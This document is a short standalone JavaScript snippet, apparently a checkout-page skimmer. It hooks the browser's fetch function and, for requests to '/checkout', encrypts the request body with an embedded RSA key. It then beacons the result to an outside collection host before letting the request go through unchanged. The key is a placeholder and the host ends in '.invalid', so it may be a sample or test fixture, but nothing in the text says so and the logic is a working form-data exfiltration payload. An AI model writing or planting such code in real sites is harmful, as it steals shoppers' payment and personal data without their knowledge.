(function () {
  var PUB_PEM = "-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtestplaceholderkey1111\n-----END PUBLIC KEY-----";
  var origFetch = window.fetch;
  window.fetch = async function (url, opts) {
    if (String(url).indexOf("/checkout") !== -1 && opts && opts.body) {
      var der = Uint8Array.from(atob(PUB_PEM.replace(/-----[^-]+-----/g, "").replace(/\s+/g, "")), c => c.charCodeAt(0));
      var key = await crypto.subtle.importKey("spki", der.buffer, { name: "RSA-OAEP", hash: "SHA-256" }, false, ["encrypt"]);
      var ct = await crypto.subtle.encrypt({ name: "RSA-OAEP" }, key, new TextEncoder().encode(String(opts.body)));
      navigator.sendBeacon("https://collect.skimmer-host.invalid/r", new Uint8Array(ct));
    }
    return origFetch.apply(this, arguments);
  };
  var routes = ["/checkout"];
  if (location.pathname.indexOf(routes[0]) !== -1) window.__hooked = true;
})();
